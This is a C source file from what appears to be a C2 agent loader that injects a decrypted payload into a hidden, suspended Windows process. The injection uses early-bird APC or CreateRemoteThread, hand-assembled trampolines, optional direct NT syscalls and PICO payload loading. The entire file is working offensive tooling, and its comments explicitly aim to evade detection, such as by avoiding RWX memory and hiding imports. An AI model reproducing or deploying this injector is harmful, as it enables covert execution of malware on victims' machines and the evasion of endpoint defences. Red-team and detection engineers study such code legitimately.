/*
 * loader_inject.c — remote injection primitives, trampoline generation,
 * sacrificial process management, and APC/CreateThread/PICO injectors.
 */

#include "loader_internal.h"

#if INJECT_DEBUG_CHILD
static void *g_inject_base = NULL; /* remote region holding trampoline+blob */
static SIZE_T g_inject_size = 0;
#endif

/* ----------------------------------------------------------------- trampoline
 */

/*
 * build_trampoline emits, at (virtual) address `tramp_addr`, a small stub
 * that calls the blob at `blob_addr` and then parks the thread forever with
 * Sleep(INFINITE). Parking is required: in the early-bird flow the APC runs
 * on the sacrificial process's primary thread before its own entry point, so
 * if the stub returned, the process would proceed into its (short-lived) own
 * code and ExitProcess would take the agent thread down with it.
 *
 * Sleep's address is resolved in *our* process; system DLLs such as kernel32
 * share one per-boot base across processes, so the absolute address is valid
 * in the freshly spawned child as well. The blob itself runs first and
 * already resolves kernel32 APIs, so the address is definitely mapped by the
 * time the stub reaches the Sleep call.
 *
 * Returns the stub size in bytes.
 */
#ifndef SELF_LOAD
/* --------------------------------------------------------- remote injection
 * Everything below is compiled out when --inject self is selected. */
#ifndef CLASSIC_INJECT
static size_t build_trampoline(unsigned char *buf, uintptr_t tramp_addr,
                               uintptr_t blob_addr, uintptr_t sleep_addr) {
#ifdef _WIN64
  uint32_t rel;
  /*
   * The APC entry follows the x64 ABI (RSP % 16 == 8) and the blob must see
   * that same alignment, exactly as it would from a normal `call`. Reserve 8
   * bytes before the call so it lands aligned; the trailing Sleep then runs
   * at RSP % 16 == 0. Skipping this makes the payload enter at RSP % 16 == 0,
   * which faults prologues that use aligned SSE spills (e.g. Crystal Palace
   * PICO entry stubs).
   */
  buf[0] = 0x48; /* sub rsp, 8 */
  buf[1] = 0x83;
  buf[2] = 0xEC;
  buf[3] = 0x08;
  rel = (uint32_t)(blob_addr - (tramp_addr + 9));
  buf[4] = 0xE8; /* call rel32 -> blob */
  memcpy(buf + 5, &rel, 4);
  buf[9] = 0xB9; /* mov ecx, 0xFFFFFFFF (INFINITE) */
  memcpy(buf + 10, "\xFF\xFF\xFF\xFF", 4);
  buf[14] = 0x48; /* mov rax, imm64 (Sleep) */
  buf[15] = 0xB8;
  memcpy(buf + 16, &sleep_addr, 8);
  buf[24] = 0xFF; /* call rax */
  buf[25] = 0xD0;
  buf[26] = 0xEB; /* jmp $ (never reached: Sleep(INFINITE) blocks) */
  buf[27] = 0xFE;
  return 28;
#else /* x86 */
  uint32_t rel = (uint32_t)(blob_addr - (tramp_addr + 5));
  buf[0] = 0xE8; /* call rel32 -> blob */
  memcpy(buf + 1, &rel, 4);
  buf[5] = 0x68; /* push 0xFFFFFFFF (INFINITE; __stdcall callee pops it) */
  memcpy(buf + 6, "\xFF\xFF\xFF\xFF", 4);
  {
    uint32_t lo = (uint32_t)sleep_addr;
    buf[10] = 0xB8; /* mov eax, imm32 (Sleep) */
    memcpy(buf + 11, &lo, 4);
  }
  buf[15] = 0xFF; /* call eax */
  buf[16] = 0xD0;
  buf[17] = 0xEB; /* jmp $ */
  buf[18] = 0xFE;
  return 19;
#endif
}

/* NT syscall layer lives in core/modules/common/ntsys.{c,h}. */

/* ---- unified injection primitives: NT syscalls on x64 (ntsys), Win32 ---- */
#endif

static BOOL inj_alloc_rw(HANDLE hproc, SIZE_T total, unsigned char **out) {
  *out = NULL;
#if NTSYS_HAVE
  if (ntsys_ready()) {
    void *b = NULL;
    SIZE_T s = total;
    if (!ntsys_alloc_rw(hproc, &b, &s)) {
      return FALSE;
    }
    *out = (unsigned char *)b;
    return TRUE;
  }
#endif
  *out = VirtualAllocEx(hproc, NULL, total, MEM_COMMIT | MEM_RESERVE,
                        PAGE_READWRITE);
  return *out != NULL;
}

static BOOL inj_write(HANDLE hproc, void *base, const void *buf, SIZE_T len) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    return ntsys_write_mem(hproc, base, buf, len);
  }
#endif
  return WriteProcessMemory(hproc, base, buf, len, NULL) != 0;
}

static BOOL inj_protect_rx(HANDLE hproc, void *base, SIZE_T len) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    return ntsys_protect_rx(hproc, &base, &len);
  }
#endif
  {
    DWORD old = 0;
    return VirtualProtectEx(hproc, base, len, PAGE_EXECUTE_READ, &old) != 0;
  }
}

#ifndef CLASSIC_INJECT
static BOOL inj_queue_apc(HANDLE hthread, void *routine) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    return ntsys_queue_apc(hthread, routine);
  }
#endif
  /* QueueUserAPC(pfnAPC, hThread, dwData): do not swap the first two
   * arguments, or the routine pointer is treated as a handle and the call
   * fails with ERROR_INVALID_HANDLE. */
  return QueueUserAPC((PAPCFUNC)(ULONG_PTR)routine, hthread, 0) != 0;
}
#endif /* !CLASSIC_INJECT */

#ifdef CLASSIC_INJECT
static HANDLE inj_create_thread(HANDLE hproc, void *routine) {
#if NTSYS_HAVE
  if (ntsys_ready()) {
    HANDLE h = NULL;
    if (ntsys_create_remote_thread(hproc, routine, &h)) {
      return h;
    }
    return NULL;
  }
#endif
  return CreateRemoteThread(hproc, NULL, 0,
                            (LPTHREAD_START_ROUTINE)(ULONG_PTR)routine, NULL, 0,
                            NULL);
}

/* ------------------------------------------------------------------ inject */

/*
 * do_inject_apc spawns the sacrificial process suspended and early-bird
 * injects the decrypted blob (QueueUserAPC). Returns NO_ERROR on success, or
 * a Win32 error code. On success the child keeps running with the agent
 * inside it. This is the default path.
 */
/* spawn_sacrificial resolves SACRIFICIAL_PROCESS and starts it suspended.
 * Fills pi on success; on failure no child handles are open. */
#endif /* CLASSIC_INJECT */

static DWORD spawn_sacrificial(PROCESS_INFORMATION *pi) {
  wchar_t sysdir[MAX_PATH];
  wchar_t sac_path[MAX_PATH];
  wchar_t cmdline[MAX_PATH * 2];
  STARTUPINFOW si;

  if (GetSystemDirectoryW(sysdir, MAX_PATH) == 0) {
    LOG(L"GetSystemDirectoryW failed: %lu", GetLastError());
    return GetLastError();
  }

  /* Bare process name -> System32; anything with a separator is a path. */
  if (wl_wcsstr(SACRIFICIAL_PROCESS, L"\\") != NULL ||
      wl_wcsstr(SACRIFICIAL_PROCESS, L"/") != NULL ||
      wl_wcsstr(SACRIFICIAL_PROCESS, L":") != NULL) {
    if (wl_wcslen(SACRIFICIAL_PROCESS) >= MAX_PATH) {
      return ERROR_BAD_LENGTH;
    }
    wl_wcscpy(sac_path, SACRIFICIAL_PROCESS);
  } else {
    size_t dir_len = wl_wcslen(sysdir);
    size_t name_len = wl_wcslen(SACRIFICIAL_PROCESS);
    if (dir_len + 1 + name_len >= MAX_PATH) {
      return ERROR_BAD_LENGTH;
    }
    memcpy(sac_path, sysdir, dir_len * sizeof(wchar_t));
    sac_path[dir_len] = L'\\';
    wl_wcscpy(sac_path + dir_len + 1, SACRIFICIAL_PROCESS);
  }
  if (GetFileAttributesW(sac_path) == INVALID_FILE_ATTRIBUTES) {
    LOG(L"process not found: %s", sac_path);
    return ERROR_FILE_NOT_FOUND;
  }

  {
    size_t path_len = wl_wcslen(sac_path);
    size_t args_len = wl_wcslen(SACRIFICIAL_ARGS);
    wchar_t *p = cmdline;
    if (path_len + 3 + (args_len != 0 ? args_len + 1 : 0) >= MAX_PATH * 2) {
      return ERROR_BAD_LENGTH;
    }
    *p++ = L'"';
    memcpy(p, sac_path, path_len * sizeof(wchar_t));
    p += path_len;
    *p++ = L'"';
    if (args_len != 0) {
      *p++ = L' ';
      wl_wcscpy(p, SACRIFICIAL_ARGS);
    } else {
      *p = L'\0';
    }
  }

  memset(&si, 0, sizeof(si));
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;
  memset(pi, 0, sizeof(*pi));

  {
    DWORD flags = CREATE_SUSPENDED;
#if INJECT_DEBUG_CHILD
    flags |= DEBUG_ONLY_THIS_PROCESS;
#endif
    if (!CreateProcessW(sac_path, cmdline, NULL, NULL, FALSE, flags, NULL, NULL,
                        &si, pi)) {
      LOG(L"CreateProcessW(%s) failed: %lu", sac_path, GetLastError());
      return GetLastError();
    }
  }
  g_child = pi->hProcess; /* control handler can kill it on stop */
  return NO_ERROR;
}

#if INJECT_DEBUG_CHILD
/*
 * debug_child_watch pumps the child's debug events. The sacrificial was
 * created with DEBUG_ONLY_THIS_PROCESS, so the loader is its debugger: every
 * first-chance exception is visible here even though the child is a separate,
 * short-lived process we cannot attach to from outside. The exception is
 * passed through (DBG_EXCEPTION_NOT_HANDLED) so the child's own VEH/SEH still
 * runs; if nothing handles it the process dies and the exit code is reported.
 *
 * Returns NO_ERROR if the child survives the verify window.
 */
static DWORD debug_child_watch(PROCESS_INFORMATION *pi) {
  DWORD start = GetTickCount();
  DWORD err = NO_ERROR;

  /* The stop event is only wired into the polling watcher; a debug build is a
   * lab probe, so just keep the symbol referenced. */
  (void)g_stop_event;

  for (;;) {
    DEBUG_EVENT de;
    DWORD cont = DBG_CONTINUE;

    if (GetTickCount() - start >= INJECT_VERIFY_MS) {
      LOG(L"payload running in process %lu", pi->dwProcessId);
      break;
    }
    if (WaitForDebugEvent(&de, 100) == 0) {
      continue; /* timeout: keep polling until the window closes */
    }

    switch (de.dwDebugEventCode) {
    case CREATE_PROCESS_DEBUG_EVENT:
      if (de.u.CreateProcessInfo.hFile != NULL) {
        CloseHandle(de.u.CreateProcessInfo.hFile);
      }
      break;
    case LOAD_DLL_DEBUG_EVENT:
      if (de.u.LoadDll.hFile != NULL) {
        CloseHandle(de.u.LoadDll.hFile);
      }
      break;
    case EXCEPTION_DEBUG_EVENT: {
      EXCEPTION_RECORD *er = &de.u.Exception.ExceptionRecord;
      const wchar_t *kind = L"-";

      if (er->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
          er->NumberParameters >= 2) {
        kind = er->ExceptionInformation[0] == 0   ? L"read"
               : er->ExceptionInformation[0] == 1 ? L"write"
                                                  : L"execute";
      }
      wprint(L"[loader] child %lu exception %08lx at %p (%s)"
             L" first_chance=%d\n",
             pi->dwProcessId, er->ExceptionCode, (void *)er->ExceptionAddress,
             kind, de.u.Exception.dwFirstChance);
      if (er->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
          er->NumberParameters >= 2) {
        wprint(L"[loader]   %s of address %p\n", kind,
               (void *)er->ExceptionInformation[1]);
        if (g_inject_base != NULL) {
          const wchar_t *loc =
              ((uintptr_t)er->ExceptionAddress >= (uintptr_t)g_inject_base &&
               (uintptr_t)er->ExceptionAddress <
                   (uintptr_t)g_inject_base + g_inject_size)
                  ? L"inside"
                  : L"outside";
          wprint(L"[loader]   fault is %s the injected region [%p..%p)\n", loc,
                 g_inject_base,
                 (void *)((uintptr_t)g_inject_base + g_inject_size));
        }
      }
      /* Let the child's own handlers deal with it, exactly as it would
       * without a debugger. */
      cont = DBG_EXCEPTION_NOT_HANDLED;
      break;
    }
    case EXIT_PROCESS_DEBUG_EVENT:
      LOG(L"process %lu exited (code %lu) right after resume; the payload "
          L"did not survive startup",
          pi->dwProcessId, de.u.ExitProcess.dwExitCode);
      err = ERROR_PROCESS_ABORTED;
      break;
    default:
      break;
    }

    ContinueDebugEvent(de.dwProcessId, de.dwThreadId, cont);
    if (err != NO_ERROR) {
      break;
    }
  }

  g_child = NULL;
  CloseHandle(pi->hProcess);
  return err;
}
#endif /* INJECT_DEBUG_CHILD */

/*
 * verify_child watches the freshly resumed child for INJECT_VERIFY_MS: an
 * early crash means the payload did not survive startup and is reported as a
 * failure. On success the child is left running on its own. The caller must
 * have closed (or NULLed) pi->hThread before calling.
 */
static DWORD verify_child(PROCESS_INFORMATION *pi) {
#if INJECT_DEBUG_CHILD
  return debug_child_watch(pi);
#else
  DWORD i;
  DWORD err = NO_ERROR;

  for (i = 0; i < INJECT_VERIFY_MS / 100; i++) {
    DWORD code = 0;
    if (g_stop_event != NULL &&
        WaitForSingleObject(g_stop_event, 100) == WAIT_OBJECT_0) {
      LOG(L"stop requested, terminating process %lu", pi->dwProcessId);
      g_child = NULL;
      TerminateProcess(pi->hProcess, 1);
      CloseHandle(pi->hProcess);
      return ERROR_CANCELLED;
    }
    /* Always pace the loop: in console (--run) mode there is no stop event
     * to wait on, and this also caps how fast we hammer GetExitCodeProcess. */
    Sleep(100);
    if (!GetExitCodeProcess(pi->hProcess, &code)) {
      LOG(L"GetExitCodeProcess failed: %lu", GetLastError());
      err = GetLastError();
      break;
    }
    if (code != STILL_ACTIVE) {
      LOG(L"process %lu exited (code %lu) right after resume; the payload "
          L"did not survive startup",
          pi->dwProcessId, code);
      err = ERROR_PROCESS_ABORTED;
      break;
    }
  }

  /* Child death inside the verify window is a failed load, not a success. */
  g_child = NULL;
  CloseHandle(pi->hProcess);
  if (err != NO_ERROR) {
    return err;
  }
  LOG(L"payload running in process %lu", pi->dwProcessId);
  return NO_ERROR;
#endif
}

static void kill_child_cleanup(PROCESS_INFORMATION *pi) {
  g_child = NULL;
  TerminateProcess(pi->hProcess, 1);
  if (pi->hThread != NULL) {
    CloseHandle(pi->hThread);
  }
  CloseHandle(pi->hProcess);
}

/* inject_fail releases an optional remote region and tears down the suspended
 * child, preserving the original error. Centralizing it keeps the injection
 * steps below straight-line (no cleanup gotos). */
static DWORD inject_fail(PROCESS_INFORMATION *pi, void *base, DWORD err) {
  if (base != NULL) {
    VirtualFreeEx(pi->hProcess, base, 0, MEM_RELEASE);
  }
  kill_child_cleanup(pi);
  return err;
}

#if defined(_WIN64)
static int classify_pico_payload(const unsigned char *payload,
                                 size_t payload_len, pico_header *pico) {
  if (pico_container_parse(payload, payload_len, pico)) {
    return 1;
  }
  if (pico_container_looks_like(payload, payload_len)) {
    return -1;
  }
  return 0;
}

static DWORD prepare_pico_buffers(const unsigned char *payload,
                                  size_t payload_len, const pico_header *pico,
                                  SIZE_T code_base, SIZE_T data_base,
                                  unsigned char **code_out,
                                  unsigned char **data_out) {
  SIZE_T code_len = (SIZE_T)pico->code_length;
  SIZE_T data_len = pico->data_length > 0 ? (SIZE_T)pico->data_length : 1;
  unsigned char *code;
  unsigned char *data;
  pico_import_ops ops;

  *code_out = NULL;
  *data_out = NULL;
  code = (unsigned char *)c2_win_alloc(NULL, code_len, PAGE_READWRITE);
  data = (unsigned char *)c2_win_alloc(NULL, data_len, PAGE_READWRITE);
  if (code == NULL || data == NULL) {
    if (code != NULL)
      c2_win_free(code);
    if (data != NULL)
      c2_win_free(data);
    return ERROR_NOT_ENOUGH_MEMORY;
  }
  SecureZeroMemory(code, code_len);
  SecureZeroMemory(data, data_len);
  if (wl_pico_import_ops(&ops) != 0 ||
      pico_container_apply_at(payload, payload_len, code, code_len, data,
                              data_len, code_base, data_base, &ops) != 0) {
    c2_win_free(code);
    c2_win_free(data);
    return ERROR_BAD_FORMAT;
  }
  *code_out = code;
  *data_out = data;
  return NO_ERROR;
}

static DWORD inject_pico_fail(PROCESS_INFORMATION *pi, void *base,
                              unsigned char *code, unsigned char *data,
                              DWORD err) {
  if (code != NULL)
    c2_win_free(code);
  if (data != NULL)
    c2_win_free(data);
  return inject_fail(pi, base, err);
}

#endif

/*
 * do_inject_apc spawns the sacrificial process suspended and early-bird
 * injects the decrypted blob (QueueUserAPC). Returns NO_ERROR on success, or
 * a Win32 error code. On success the child keeps running with the agent
 * inside it. This is the default path.
 */
#ifndef CLASSIC_INJECT
#if defined(_WIN64)
static DWORD do_inject_pico_apc(PROCESS_INFORMATION *pi,
                                const unsigned char *payload,
                                size_t payload_len, const pico_header *pico,
                                FARPROC sleep_fn) {
  unsigned char tramp[32];
  unsigned char *base = NULL;
  unsigned char *code = NULL;
  unsigned char *data = NULL;
  SYSTEM_INFO si;
  SIZE_T tramp_len, code_len, code_off, code_end, data_len, data_off, total;
  uintptr_t remote_code, remote_data;
  DWORD err;

  GetSystemInfo(&si);
  SIZE_T page = si.dwPageSize != 0 ? (SIZE_T)si.dwPageSize : 4096u;
  tramp_len = build_trampoline(tramp, 0, 0, 0);
  code_off = (tramp_len + 0xF) & ~(SIZE_T)0xF;
  code_len = (SIZE_T)pico->code_length;
  if (code_len > (SIZE_T)-1 - code_off) {
    return inject_fail(pi, NULL, ERROR_BAD_LENGTH);
  }
  code_end = code_off + code_len;
  if (code_end > (SIZE_T)-1 - (page - 1)) {
    return inject_fail(pi, NULL, ERROR_BAD_LENGTH);
  }
  data_off = ((code_end + page - 1) / page) * page;
  data_len = pico->data_length > 0 ? (SIZE_T)pico->data_length : 1;
  if (data_off > (SIZE_T)-1 - data_len) {
    return inject_fail(pi, NULL, ERROR_BAD_LENGTH);
  }
  total = data_off + data_len;
  if (!inj_alloc_rw(pi->hProcess, total, &base)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
#if INJECT_DEBUG_CHILD
  g_inject_base = base;
  g_inject_size = total;
#endif
  remote_code = (uintptr_t)base + code_off;
  remote_data = (uintptr_t)base + data_off;
  err = prepare_pico_buffers(payload, payload_len, pico, remote_code,
                             remote_data, &code, &data);
  if (err != NO_ERROR) {
    return inject_pico_fail(pi, base, code, data, err);
  }
  if (!inj_write(pi->hProcess, (void *)remote_code, code, code_len)) {
    err = GetLastError();
    return inject_pico_fail(pi, base, code, data, err);
  }
  if (!inj_write(pi->hProcess, (void *)remote_data, data, data_len)) {
    err = GetLastError();
    return inject_pico_fail(pi, base, code, data, err);
  }
  c2_win_free(code);
  c2_win_free(data);
  code = NULL;
  data = NULL;
  tramp_len = build_trampoline(
      tramp, (uintptr_t)base,
      (uintptr_t)(remote_code + (uintptr_t)pico->entry_address),
      (uintptr_t)sleep_fn);
  if (!inj_write(pi->hProcess, base, tramp, tramp_len)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  if (!inj_protect_rx(pi->hProcess, base, data_off)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  if (!inj_queue_apc(pi->hThread, base)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  if (ResumeThread(pi->hThread) == (DWORD)-1) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  CloseHandle(pi->hThread);
  pi->hThread = NULL;
  return verify_child(pi);
}

#endif

static DWORD do_inject_apc(const unsigned char *payload, size_t payload_len) {
  PROCESS_INFORMATION pi;
  unsigned char tramp[32];
  size_t tramp_len, blob_off, total;
  unsigned char *base = NULL;
  unsigned char *blob_addr;
  FARPROC sleep_fn;
  DWORD err;
#if defined(_WIN64)
  pico_header pico;
  int pico_kind;

  pico_kind = classify_pico_payload(payload, payload_len, &pico);
  if (pico_kind < 0) {
    return ERROR_BAD_FORMAT;
  }
  if (pico_kind > 0 && pico_container_has_imports(payload, payload_len)) {
    return ERROR_BAD_FORMAT;
  }
#endif
  err = spawn_sacrificial(&pi);
  if (err != NO_ERROR) {
    return err;
  }

  /* Sleep is already a static import of this module (verify_child uses it),
   * and kernel32 shares one per-boot base across processes, so take the
   * address directly instead of resolving kernel32!Sleep at runtime. This
   * removes the GetModuleHandleW/GetProcAddress pair, which only served to
   * advertise the import the trampoline needs. */
  sleep_fn = (FARPROC)(uintptr_t)(void *)c2_wa.sleep;
#if defined(_WIN64)
  if (pico_kind > 0) {
    return do_inject_pico_apc(&pi, payload, payload_len, &pico, sleep_fn);
  }
#endif

  tramp_len = build_trampoline(tramp, 0, 0, 0); /* size probe */
  blob_off = (tramp_len + 0xF) & ~(size_t)0xF;
  if (payload_len > (SIZE_T)-1 - blob_off) {
    LOG(L"payload too large");
    return inject_fail(&pi, base, ERROR_BAD_LENGTH);
  }
  total = blob_off + payload_len;

  /* RW first, flip to RX after the write: a permanent RWX region is an
   * obvious red flag, and the payload only needs to be executable once it
   * runs (the trampoline and blob are not self-modifying). */
  if (!inj_alloc_rw(pi.hProcess, total, &base)) {
    err = GetLastError();
    LOG(L"region allocation failed: %lu", err);
    return inject_fail(&pi, base, err);
  }

  blob_addr = base + blob_off;
#if INJECT_DEBUG_CHILD
  g_inject_base = base;
  g_inject_size = total;
#endif
  if (!inj_write(pi.hProcess, blob_addr, payload, payload_len)) {
    err = GetLastError();
    LOG(L"payload write failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  tramp_len = build_trampoline(tramp, (uintptr_t)base, (uintptr_t)blob_addr,
                               (uintptr_t)sleep_fn);
  if (!inj_write(pi.hProcess, base, tramp, tramp_len)) {
    err = GetLastError();
    LOG(L"trampoline write failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  if (!inj_protect_rx(pi.hProcess, base, total)) {
    err = GetLastError();
    LOG(L"protect RX failed: %lu", err);
    return inject_fail(&pi, base, err);
  }

  /* Early bird: run the blob as the child's first user-mode APC. */
  if (!inj_queue_apc(pi.hThread, base)) {
    err = GetLastError();
    LOG(L"APC queue failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  if (ResumeThread(pi.hThread) == (DWORD)-1) {
    err = GetLastError();
    LOG(L"ResumeThread failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  /* From here on the child runs on its own; the thread handle is no longer
   * needed and must not be closed again by the cleanup paths below. */
  CloseHandle(pi.hThread);
  pi.hThread = NULL;

  return verify_child(&pi);
}

/*
 * do_inject_ct is the classic CreateRemoteThread variant (Cobalt Strike
 * style): the blob is written into the suspended child and started directly
 * as a remote thread, then the primary thread is resumed. There is no
 * parked primary thread here, so the sacrificial process also runs its own
 * code afterwards - choose a sacrificial that stays alive, or the process
 * may exit right after the payload starts. Compiled in when CLASSIC_INJECT
 * is defined (build.sh --inject ct).
 */
#endif

#ifdef CLASSIC_INJECT
#if defined(_WIN64)
static DWORD do_inject_pico_ct(PROCESS_INFORMATION *pi,
                               const unsigned char *payload, size_t payload_len,
                               const pico_header *pico) {
  unsigned char *base = NULL;
  unsigned char *code = NULL;
  unsigned char *data = NULL;
  HANDLE remote;
  SYSTEM_INFO si;
  SIZE_T page, code_len, code_alloc, data_len, total;
  DWORD err;

  GetSystemInfo(&si);
  page = si.dwPageSize != 0 ? (SIZE_T)si.dwPageSize : 4096u;
  code_len = (SIZE_T)pico->code_length;
  if (code_len > (SIZE_T)-1 - (page - 1)) {
    return inject_fail(pi, NULL, ERROR_BAD_LENGTH);
  }
  code_alloc = ((code_len + page - 1) / page) * page;
  data_len = pico->data_length > 0 ? (SIZE_T)pico->data_length : 1;
  if (code_alloc == 0 || code_alloc > (SIZE_T)-1 - data_len) {
    return inject_fail(pi, NULL, ERROR_BAD_LENGTH);
  }
  total = code_alloc + data_len;
  if (!inj_alloc_rw(pi->hProcess, total, &base)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
#if INJECT_DEBUG_CHILD
  g_inject_base = base;
  g_inject_size = total;
#endif
  err = prepare_pico_buffers(
      payload, payload_len, pico, (SIZE_T)(uintptr_t)base,
      (SIZE_T)(uintptr_t)(base + code_alloc), &code, &data);
  if (err != NO_ERROR) {
    return inject_pico_fail(pi, base, code, data, err);
  }
  if (!inj_write(pi->hProcess, base, code, code_len)) {
    err = GetLastError();
    return inject_pico_fail(pi, base, code, data, err);
  }
  if (!inj_write(pi->hProcess, base + code_alloc, data, data_len)) {
    err = GetLastError();
    return inject_pico_fail(pi, base, code, data, err);
  }
  c2_win_free(code);
  c2_win_free(data);
  code = NULL;
  data = NULL;
  if (!inj_protect_rx(pi->hProcess, base, code_alloc)) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  remote = inj_create_thread(pi->hProcess, base + pico->entry_address);
  if (remote == NULL) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  CloseHandle(remote);
  if (ResumeThread(pi->hThread) == (DWORD)-1) {
    err = GetLastError();
    return inject_fail(pi, base, err);
  }
  CloseHandle(pi->hThread);
  pi->hThread = NULL;
  return verify_child(pi);
}

#endif

static DWORD do_inject_ct(const unsigned char *payload, size_t payload_len) {
  PROCESS_INFORMATION pi;
  unsigned char *base = NULL;
  HANDLE remote;
  DWORD err;
#if defined(_WIN64)
  pico_header pico;
  int pico_kind;

  pico_kind = classify_pico_payload(payload, payload_len, &pico);
  if (pico_kind < 0) {
    return ERROR_BAD_FORMAT;
  }
  if (pico_kind > 0 && pico_container_has_imports(payload, payload_len)) {
    return ERROR_BAD_FORMAT;
  }
#endif
  err = spawn_sacrificial(&pi);
  if (err != NO_ERROR) {
    return err;
  }
#if defined(_WIN64)
  if (pico_kind > 0) {
    return do_inject_pico_ct(&pi, payload, payload_len, &pico);
  }
#endif

  if (!inj_alloc_rw(pi.hProcess, payload_len, &base)) {
    err = GetLastError();
    LOG(L"region allocation failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
#if INJECT_DEBUG_CHILD
  g_inject_base = base;
  g_inject_size = payload_len;
#endif
  if (!inj_write(pi.hProcess, base, payload, payload_len)) {
    err = GetLastError();
    LOG(L"payload write failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  if (!inj_protect_rx(pi.hProcess, base, payload_len)) {
    err = GetLastError();
    LOG(L"protect RX failed: %lu", err);
    return inject_fail(&pi, base, err);
  }

  remote = inj_create_thread(pi.hProcess, base);
  if (remote == NULL) {
    err = GetLastError();
    LOG(L"remote thread creation failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  CloseHandle(remote);

  if (ResumeThread(pi.hThread) == (DWORD)-1) {
    err = GetLastError();
    LOG(L"ResumeThread failed: %lu", err);
    return inject_fail(&pi, base, err);
  }
  CloseHandle(pi.hThread);
  pi.hThread = NULL;

  return verify_child(&pi);
}
#endif

/* do_inject runs the build-time selected remote-injection flavor. */
DWORD do_inject(const unsigned char *payload, size_t payload_len) {
#ifdef CLASSIC_INJECT
  return do_inject_ct(payload, payload_len);
#else
  return do_inject_apc(payload, payload_len);
#endif
}
#endif /* !SELF_LOAD */

#ifdef SELF_LOAD
typedef int loader_inject_empty_tu_t;
#endif
